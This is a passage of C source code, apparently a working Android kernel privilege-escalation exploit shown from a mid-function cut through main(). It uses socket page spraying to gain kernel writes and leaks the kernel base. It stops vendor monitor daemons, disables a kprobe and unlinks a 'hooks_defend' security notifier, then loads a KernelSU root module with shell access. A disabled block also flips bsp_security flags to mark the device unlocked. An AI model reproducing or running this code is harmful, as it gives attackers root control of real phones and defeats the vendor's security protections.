        if (rr != (ssize_t)UDS_LEN) {
          printf("[x6] recv fail r=%zd errno=%d\n", rr, errno);
          rc = 1;
          break;
        }
        trace_begin();
        rr = send(sv[hit_s][1], pl, UDS_LEN, 0);
        trace_end();
        if (rr != (ssize_t)UDS_LEN) {
          printf("[x6] send fail r=%zd errno=%d\n", rr, errno);
          rc = 1;
          break;
        }
        n = read_cpu(g_cpu, buf, MAXBUF);
        {
          int n3 = last_order3_pfn(buf, n, &opfn);
          if (n3 <= 0 || opfn != hit_pfn) {
            printf("[x6] respray pfn mismatch n3=%d pfn=%#llx want=%#llx\n", n3,
                   (unsigned long long)opfn, (unsigned long long)hit_pfn);
            rc = 1;
            break;
          }
        }
        if (ch[t0][child_i] < 0) {
          printf("[x6] no child left\n");
          rc = 1;
          break;
        }
        printf("[x6] write[%d] %s target=%#llx amt=%u child=%d\n", wi,
               ws[wi].name, (unsigned long long)target, ws[wi].amt,
               ch[t0][child_i]);
        {
          int cfd = ch[t0][child_i];
          int cr;
          ch[t0][child_i] = -1;
          child_i++;
          g_stage = 100 + wi;
          cr = close(cfd);
          g_stage = 200 + wi;
          printf("[x6] close(%d) ret=%d errno=%d\n", cfd, cr, errno);
        }
        for (tries = 0; tries < 400; tries++) {
          int ok;
          if (tries == 0) {
            g_stage = 300 + wi;
            printf("[x6] check probe kind=%d idx=%d\n", ws[wi].kind,
                   ws[wi].idx);
          }
          ok = check_write_result(ws[wi].kind, ws[wi].idx);
          if (ok == 1) {
            seen = 1;
            break;
          }
          usleep(5000);
        }
        if (!seen) {
          printf("[x6] write[%d] %s not observed (tries=%d)\n", wi, ws[wi].name,
                 tries);
          dump_cred_status("after-fail");
          rc = 1;
          break;
        }
        printf("[x6] write[%d] %s OK after %d polls\n", wi, ws[wi].name, tries);
      }
      /* phase 2: disarm hooks_defend notifier, then load kernelsu */
      if (rc == 0) {
        struct wctx wc;
        wc.sv = (int (*)[2])sv;
        wc.pl = pl;
        wc.rb = rb;
        wc.buf = buf;
        wc.hit_s = hit_s;
        wc.hit_va = hit_va;
        wc.hit_pfn = hit_pfn;
        wc.slide = slide;
        wc.t0 = t0;
        wc.child_i = &child_i;
        wc.rc = &rc;
        wc.pb = pb;
        sig_named("aee_aed", SIGSTOP, "stop aee");
        sig_named("bspservice", SIGSTOP, "stop bsp");

        {
          uint64_t mb = perf_bsp_leak(slide);
          if (!mb) {
            printf("[x6] perf leak base FAILED\n");
            rc = 1;
          } else {
            uint64_t kp = mb + 0x6238ULL;
            uint64_t ph = 0, cur = 0;
            printf("[x6] modbase=%#llx kp=%#llx\n", (unsigned long long)mb,
                   (unsigned long long)kp);
            if (kread_setup() != 0) {
              printf("[x6] kread setup failed\n");
              rc = 1;
            } else if (neutralize_vr_sys_exit(&wc, slide) != 0) {
              printf("[x6] vr sys_exit neutralization failed\n");
              rc = 1;
            } else if (kread64(kp + 0x40, &ph) != 0) {
              printf("[x6] read pre_handler failed\n");
              rc = 1;
            } else {
              printf("[x6] load_module kprobe pre_handler=%#llx\n",
                     (unsigned long long)ph);
              if (ph != 0) {
                if (do_wr(&wc, kp + 0x40, (uint32_t)ph, "ph-lo") != 0)
                  rc = 1;
                if (rc == 0) {
                  int tries;
                  for (tries = 0; tries < 100; tries++) {
                    if (kread64(kp + 0x40, &cur) == 0 &&
                        (uint32_t)cur == 0)
                      break;
                    usleep(5000);
                  }
                  printf("[x6] ph after lo=%#llx\n",
                         (unsigned long long)cur);
                  if ((uint32_t)cur != 0)
                    rc = 1;
                }
                if (rc == 0) {
                  if (do_wr(&wc, kp + 0x44, (uint32_t)(ph >> 32),
                            "ph-hi") != 0)
                    rc = 1;
                  if (rc == 0) {
                    int tries;
                    for (tries = 0; tries < 100; tries++) {
                      if (kread64(kp + 0x40, &cur) == 0 && cur == 0)
                        break;
                      usleep(5000);
                    }
                    printf("[x6] ph after hi=%#llx\n",
                           (unsigned long long)cur);
                    if (cur != 0)
                      rc = 1;
                  }
                }
              } else {
                printf("[x6] pre_handler already zero\n");
              }
            }
            if (rc == 0) {
              uint64_t head_field =
                  0xffffffc00a1ce2c0ULL + slide + 0x40ULL;
              uint64_t head = 0, node = 0, prev = 0, guard = 0, gprev = 0,
                       gnext = 0, gcall = 0;
              uint64_t q[2], v[2];
              if (kread64(head_field, &head) != 0 || !is_kptr(head)) {
                printf("[x6] head read fail head=%#llx\n",
                       (unsigned long long)head);
                rc = 1;
              } else {
                printf("[x6] nl head=%#llx\n", (unsigned long long)head);
                node = head;
                for (int depth = 0; depth < 64 && is_kptr(node); depth++) {
                  q[0] = node;
                  q[1] = node + 8;
                  if (kread_batch(q, 2, v) != 0) {
                    printf("[x6] node read fail node=%#llx\n",
                           (unsigned long long)node);
                    rc = 1;
                    break;
                  }
                  printf("[x6] nl depth=%d node=%#llx call=%#llx "
                         "next=%#llx\n",
                         depth, (unsigned long long)node,
                         (unsigned long long)v[0],
                         (unsigned long long)v[1]);
                  if (v[0] >= mb && v[0] < mb + 0x3484ULL) {
                    guard = node;
                    gprev = prev;
                    gnext = v[1];
                    gcall = v[0];
                    break;
                  }
                  if (v[1] == 0 || (v[1] >> 48) != 0xffffULL) {
                    printf("[x6] nl invalid next=%#llx at node=%#llx; "
                           "treating guard as absent\n",
                           (unsigned long long)v[1],
                           (unsigned long long)node);
                    rc = 1;
                    break;
                  }
                  prev = node;
                  node = v[1];
                }
                if (!guard) {
                  printf("[x6] guard already absent in module_notify_list; "
                         "skipping unlink\n");
                } else {
                  uint64_t field = gprev ? (gprev + 8) : head_field;
                  uint64_t oldp = gprev ? guard : head;
                  uint64_t newp = gnext;
                  uint32_t dlo = (uint32_t)oldp - (uint32_t)newp;
                  uint32_t dhi =
                      (uint32_t)(oldp >> 32) - (uint32_t)(newp >> 32);
                  printf("[x6] unlink guard=%#llx call=%#llx prev=%#llx "
                         "next=%#llx field=%#llx old=%#llx new=%#llx "
                         "dlo=%#x dhi=%#x\n",
                         (unsigned long long)guard,
                         (unsigned long long)gcall,
                         (unsigned long long)gprev,
                         (unsigned long long)gnext,
                         (unsigned long long)field,
                         (unsigned long long)oldp,
                         (unsigned long long)newp, dlo, dhi);
                  if (dlo) {
                    if (do_wr(&wc, field, dlo, "unlink-lo") != 0)
                      rc = 1;
                    if (rc == 0) {
                      int tries;
                      for (tries = 0; tries < 100; tries++) {
                        if (kread64(field, &cur) == 0 &&
                            (uint32_t)cur == (uint32_t)newp)
                          break;
                        usleep(5000);
                      }
                      printf("[x6] field after lo=%#llx\n",
                             (unsigned long long)cur);
                      if ((uint32_t)cur != (uint32_t)newp)
                        rc = 1;
                    }
                  }
                  if (rc == 0 && dhi) {
                    if (do_wr(&wc, field + 4, dhi, "unlink-hi") != 0)
                      rc = 1;
                    if (rc == 0) {
                      int tries;
                      for (tries = 0; tries < 100; tries++) {
                        if (kread64(field, &cur) == 0 && cur == newp)
                          break;
                        usleep(5000);
                      }
                      printf("[x6] field after hi=%#llx\n",
                             (unsigned long long)cur);
                      if (cur != newp)
                        rc = 1;
                    }
                  }
                  if (rc == 0) {
                    uint64_t fv = 0, h2 = 0, n2 = 0;
                    if (kread64(field, &fv) != 0) {
                      rc = 1;
                    } else if (fv != newp) {
                      printf("[x6] unlink verify failed fv=%#llx want=%#llx\n",
                             (unsigned long long)fv,
                             (unsigned long long)newp);
                      rc = 1;
                    } else if (kread64(head_field, &h2) != 0) {
                      rc = 1;
                    } else {
                      printf("[x6] unlink head now=%#llx expect=%#llx\n",
                             (unsigned long long)h2,
                             (unsigned long long)newp);
                      n2 = h2;
                      for (int depth = 0; depth < 64 && is_kptr(n2);
                           depth++) {
                        q[0] = n2;
                        q[1] = n2 + 8;
                        if (kread_batch(q, 2, v) != 0) {
                          rc = 1;
                          break;
                        }
                        if (v[0] >= mb && v[0] < mb + 0x3484ULL) {
                          printf("[x6] guard still present node=%#llx\n",
                                 (unsigned long long)n2);
                          rc = 1;
                          break;
                        }
                        n2 = v[1];
                      }
                      if (rc == 0)
                        printf("[x6] notifier unlink verified absent\n");
                    }
                  }
                }
              }
            }
          }
        }

        kread_teardown();
        if (rc == 0) {
          printf("[x6] loading kernelsu slide=%#llx\n",
                 (unsigned long long)slide);
          if (slide & 0x1fffffULL) {
            printf("[x6] unaligned slide %#llx; refusing to load ko\n",
                   (unsigned long long)slide);
            rc = 1;
          }
        }
        if (rc == 0) {
          printf("[x6] rebinding ko base=%s live=%s slide=%#llx\n",
                 KO_BASE_PATH, KO_LIVE_PATH, (unsigned long long)slide);
          if (rebind_ko(KO_BASE_PATH, KO_LIVE_PATH, slide) != 0) {
            printf("[x6] ko rebind failed\n");
            rc = 1;
          }
        }
        if (rc == 0) {
          int fd;
          long r2;
          fd = open(KO_LIVE_PATH, O_RDONLY | O_CLOEXEC);
          printf("[x6] ksu fd=%d errno=%d\n", fd, errno);
          if (fd < 0) {
            rc = 1;
          } else {
            dump_kmsg_clear();
            errno = 0;
            r2 = syscall(SYS_finit_module, fd, "allow_shell=1", 0);
            printf("[x6] ksu finit ret=%ld errno=%d\n", r2, errno);
            close(fd);
            dump_kmsg_show("ksu_finit");
            fflush(stdout);
            if (r2 != 0)
              rc = 1;
          }
        }
        if (rc == 0) {
          FILE *pm;
          char line[512];
          int seen = 0;
          int sysfs_present;
          errno = 0;
          sysfs_present = (access("/sys/module/kernelsu", F_OK) == 0);
          printf("[x6] sysfs /sys/module/kernelsu present=%d errno=%d\n",
                 sysfs_present, errno);
          errno = 0;
          pm = fopen("/proc/modules", "r");
          if (pm) {
            while (fgets(line, sizeof(line), pm)) {
              if (!strncmp(line, "kernelsu ", 9)) {
                printf("[x6] module: %s", line);
                seen = 1;
                break;
              }
            }
            fclose(pm);
          } else {
            printf("[x6] /proc/modules open errno=%d\n", errno);
          }
          printf("[x6] kernelsu listed=%d sysfs=%d\n", seen, sysfs_present);
          if (!seen && !sysfs_present)
            rc = 1;
          dump_cred_status("after-ksu");
        }

        sig_named("aee_aed", SIGCONT, "cont aee");
        sig_named("bspservice", SIGCONT, "cont bsp");
      }
      /* cleanup: respray a zero page so any later child close is a no-op */
      {
        pcp_x6_reset(pb, g_cpu, "cleanup");
        memset(pl + FRAG_OFF, 0, PAGE_LEN);
        trace_begin();
        recv(sv[hit_s][0], rb, UDS_LEN, 0);
        trace_end();
        trace_begin();
        send(sv[hit_s][1], pl, UDS_LEN, 0);
        trace_end();
        n = read_cpu(g_cpu, buf, MAXBUF);
        {
          uint64_t z = 0;
          int n3 = last_order3_pfn(buf, n, &z);
          printf("[x6] cleanup respray n3=%d pfn=%#llx same=%d\n", n3,
                 (unsigned long long)z, (int)(z == hit_pfn));
        }
      }
      dump_cred_status("after");
      printf("[x6] exploit rc=%d\n", rc);
      if (0) {
        perf_bsp_leak(slide);
        {
          FILE *kf;
          char lb[256];
          int kn = 0, knz = 0, i;
          long lrc;
          printf("[x6] == post stage2 ==\n");
          /* xprobe15: bsp_security attributes + flag writes */
          {
            DIR *d = opendir("/sys/kernel/bsp_security");
            struct dirent *de;
            if (d) {
              while ((de = readdir(d)) != NULL) {
                char pp[256], bb[256];
                int fd, nn;
                if (de->d_name[0] == '.')
                  continue;
                snprintf(pp, sizeof(pp), "/sys/kernel/bsp_security/%s",
                         de->d_name);
                fd = open(pp, O_RDONLY | O_CLOEXEC);
                if (fd < 0) {
                  printf("[x6] attr %-14s rd-open errno=%d\n", de->d_name,
                         errno);
                  continue;
                }
                memset(bb, 0, sizeof(bb));
                nn = (int)read(fd, bb, sizeof(bb) - 1);
                close(fd);
                printf("[x6] attr %-14s n=%d val=%s\n", de->d_name, nn,
                       nn >= 0 ? bb : "(err)");
              }
              closedir(d);
            } else {
              printf("[x6] opendir bsp_security errno=%d\n", errno);
            }
          }
          {
            static const char *an[] = {
                "def_on",       "rem_authed",  "em_authed",
                "vroot_authed", "unlocked",    "compile_mode",
                "insko_dfd_on", "kptr_dfd_on", "dbgfs_dfd_on"};
            static const char *av[] = {"0", "1", "1", "1", "1",
                                       "1", "0", "0", "0"};
            int ti;
            for (ti = 0; ti < (int)(sizeof(an) / sizeof(an[0])); ti++) {
              char pp[128], bb[128];
              int fd, nn;
              snprintf(pp, sizeof(pp), "/sys/kernel/bsp_security/%s", an[ti]);
              errno = 0;
              fd = open(pp, O_WRONLY | O_CLOEXEC);
              if (fd < 0) {
                printf("[x6] wr %s open errno=%d\n", an[ti], errno);
                continue;
              }
              errno = 0;
              nn = (int)write(fd, av[ti], strlen(av[ti]));
              printf("[x6] wr %s <- '%s' ret=%d errno=%d\n", an[ti], av[ti], nn,
                     errno);
              close(fd);
              fd = open(pp, O_RDONLY | O_CLOEXEC);
              nn = -1;
              memset(bb, 0, sizeof(bb));
              if (fd >= 0) {
                nn = (int)read(fd, bb, sizeof(bb) - 1);
                close(fd);
              }
              printf("[x6] rdback %s n=%d val=%s\n", an[ti], nn,
                     nn >= 0 ? bb : "");
            }
          }
          {
            static const char *sp[] = {
                "/sys/module/hooks_defend/sections/.text",
                "/sys/module/hooks_defend/sections/.data",
                "/sys/module/hooks_defend/sections/.data._cs",
                "/proc/sys/kernel/kptr_restrict",
            };
            int ti;
            for (ti = 0; ti < 4; ti++) {
              FILE *ff = fopen(sp[ti], "r");
              char bb[160] = "";
              if (ff) {
                if (fgets(bb, sizeof(bb), ff))
                  printf("[x6] file %s = %s", sp[ti], bb);
                else
                  printf("[x6] file %s empty\n", sp[ti]);
                fclose(ff);
              } else {
                printf("[x6] file %s errno=%d\n", sp[ti], errno);
              }
            }
            {
              FILE *ff = fopen("/proc/kallsyms", "r");
              char bb[256];
              int ii;
              for (ii = 0; ii < 3 && ff && fgets(bb, sizeof(bb), ff); ii++)
                printf("[x6] kallsyms: %s", bb);
              if (ff)
                fclose(ff);
            }
          }
          {
            FILE *kf2 = fopen("/sys/fs/selinux/enforce", "r");
            char eb[64];
            if (kf2) {
              if (fgets(eb, sizeof(eb), kf2))
                printf("[x6] enforce=%s", eb);
              fclose(kf2);
            } else
              printf("[x6] enforce fopen errno=%d\n", errno);
          }
          /* /proc/bootconfig (mode 0440 root:system; readable as uid0) */
          {
            FILE *f = fopen("/proc/bootconfig", "r");
            char bl[1024];
            int nn = 0;
            if (f) {
              while (fgets(bl, sizeof(bl), f) && nn < 2000) {
                if (nn < 200 || strstr(bl, "module") || strstr(bl, "black") ||
                    strstr(bl, "kernu"))
                  printf("[x6] bc: %s", bl);
                nn++;
              }
              fclose(f);
              printf("[x6] bootconfig lines=%d\n", nn);
            } else
              printf("[x6] bootconfig fopen errno=%d\n", errno);
          }
          {
            FILE *f =
                fopen("/sys/module/kernel/parameters/module_blacklist", "r");
            char bl[512];
            if (f) {
              if (fgets(bl, sizeof(bl), f))
                printf("[x6] module_blacklist=%s", bl);
              else
                printf("[x6] module_blacklist empty errno=%d\n", errno);
              fclose(f);
            } else
              printf("[x6] module_blacklist fopen errno=%d\n", errno);
          }
          {
            FILE *f = fopen("/proc/sys/kernel/modules_disabled", "r");
            char bl[64];
            if (f) {
              if (fgets(bl, sizeof(bl), f))
                printf("[x6] modules_disabled=%s", bl);
              fclose(f);
            }
          }
          /* finit_module on three ko images, each with cleared dmesg */
          {
            static const char *kos[] = {
                "/data/local/tmp/kernelsu-r77-6172.ko",
                "/data/local/tmp/kernelsu-r75-6172.ko",
                "/data/local/tmp/kernelsu-fresh-device-7c9fbf7c.ko",
            };
            int ti;
            for (ti = 0; ti < 3; ti++) {
              char tag[32];
              int fd;
              long r2;
              snprintf(tag, sizeof(tag), "finit%d", ti);
              errno = 0;
              fd = open(kos[ti], O_RDONLY | O_CLOEXEC);
              printf("[x6] %s open %s fd=%d errno=%d\n", tag, kos[ti], fd,
                     errno);
              if (fd < 0)
                continue;
              dump_kmsg_clear();
              errno = 0;
              r2 = syscall(SYS_finit_module, fd, "", 0);
              printf("[x6] %s finit ret=%ld errno=%d\n", tag, r2, errno);
              close(fd);
              dump_kmsg_show(tag);
              fflush(stdout);
            }
          }
          /* init_module with 64 zero bytes -> passes len check, hits
           * security_kernel_load_data then load_module */
          {
            char zb[64];
            long r2;
            memset(zb, 0, sizeof(zb));
            dump_kmsg_clear();
            errno = 0;
            r2 = syscall(SYS_init_module, zb, 64UL, "");
            printf("[x6] init64 ret=%ld errno=%d\n", r2, errno);
            dump_kmsg_show("init64");
            fflush(stdout);
          }
          /* finit on a tiny file created in /dev (tmpfs) */
          {
            int fd;
            long r2;
            dump_kmsg_clear();
            fd = open("/dev/xp14_tmp", O_RDWR | O_CREAT | O_TRUNC, 0644);
            if (fd >= 0) {
              write(fd, "AAAA", 4);
              close(fd);
              fd = open("/dev/xp14_tmp", O_RDONLY | O_CLOEXEC);
            }
            printf("[x6] finit_tmpfd=%d errno=%d\n", fd, errno);
            if (fd >= 0) {
              errno = 0;
              r2 = syscall(SYS_finit_module, fd, "", 0);
              printf("[x6] finit_tmp ret=%ld errno=%d\n", r2, errno);
              close(fd);
            }
            dump_kmsg_show("finit_tmp");
            unlink("/dev/xp14_tmp");
            fflush(stdout);
          }
          printf("[x6] post done\n");
          fflush(stdout);
        }
      }
    }
  }

  /* validate re-spray: recv the hit dgram (free page) then send again
   * (should pop the same page from pcp LIFO) */
  if (hit_send >= 0 && !g_x6) {
    int it;
    for (it = 0; it < 3; it++) {
      unsigned char *rb = malloc(UDS_LEN);
      ssize_t rr;
      trace_begin();
      rr = recv(sv[hit_s][0], rb, UDS_LEN, 0);
      trace_end();
      free(rb);
      printf("[r3] respray[%d] recv r=%zd\n", it, rr);
      if (rr != (ssize_t)UDS_LEN)
        break;
      trace_begin();
      rr = send(sv[hit_s][1], pl, UDS_LEN, 0);
      trace_end();
      printf("[r3] respray[%d] send r=%zd\n", it, rr);
      if (rr != (ssize_t)UDS_LEN)
        break;
      n = read_cpu(g_cpu, buf, MAXBUF);
      {
        int same = 0, n3 = 0;
        for (k = 8; k + 32 <= (size_t)n; k += 4) {
          uint64_t pfn;
          uint32_t order;
          if (u32(buf, k - 4) != (uint32_t)g_me)
            continue;
          pfn = u64(buf, k);
          order = u32(buf, k + 8);
          if (pfn >= (1ULL << 26) || order > 4)
            continue;
          if (order == 3) {
            n3++;
            if (pfn == hit_pfn)
              same = 1;
            printf("[r3] respray[%d] order3 pfn=%#llx same=%d\n", it,
                   (unsigned long long)pfn, pfn == hit_pfn);
          }
        }
        printf("[r3] respray[%d] n3=%d same=%d\n", it, n3, same);
      }
    }
  }

  /* keep all fds alive in a holder child; parent exits */
  printf("[r3] DONE made=%d nch=%d nsv=%d hit_send=%d hit_triggers=%d\n", made,
         nch, nsv, hit_send, hit_triggers);
  {
    pid_t p = fork();
    if (p == 0) {
      close(0);
      close(1);
      close(2);
      for (;;)
        pause();
    }
    printf("[r3] holder pid=%d\n", (int)p);
  }
  fflush(stdout);
  return 0;
}

int main(int argc, char **argv) {
  setvbuf(stdout, NULL, _IONBF, 0);
  if (argc > 1)
    g_cpu = atoi(argv[1]);
  g_me = getpid();
  pin(g_cpu);
  const char *mode = argc > 2 ? argv[2] : "r3";
  if (!strcmp(mode, "rebind")) {
    uint64_t ns;
    int r;
    if (argc < 6) {
      fprintf(stderr, "usage: %s <cpu> rebind <src.ko> <dst.ko> <new_slide_hex>\n",
              argv[0]);
      return 2;
    }
    ns = strtoull(argv[5], NULL, 16);
    r = rebind_ko(argv[3], argv[4], ns);
    printf("[rebind] %s -> %s slide=%#llx rc=%d\n", argv[3], argv[4],
           (unsigned long long)ns, r);
    return r ? 1 : 0;
  }
  setup_events();
  if (!strcmp(mode, "leak")) {
    uint64_t slide = 0, cred = 0;
    if (do_leak(&slide, &cred) == 0)
      printf("[leak] RESULT slide=%#llx cred=%#llx\n",
             (unsigned long long)slide, (unsigned long long)cred);
    else
      printf("[leak] FAILED\n");
  } else if (!strcmp(mode, "r3") || !strcmp(mode, "x6")) {
    int nt = argc > 3 ? atoi(argv[3]) : 300;
    int nch = argc > 4 ? atoi(argv[4]) : 0;
    int nd = argc > 5 ? atoi(argv[5]) : 128;
    g_x6 = !strcmp(mode, "x6");
    if (argc > 6 && !strcmp(argv[6], "nokp"))
      g_skipkp = 1;
    do_r3(nt, nch, nd);
  }
  return 0;
}
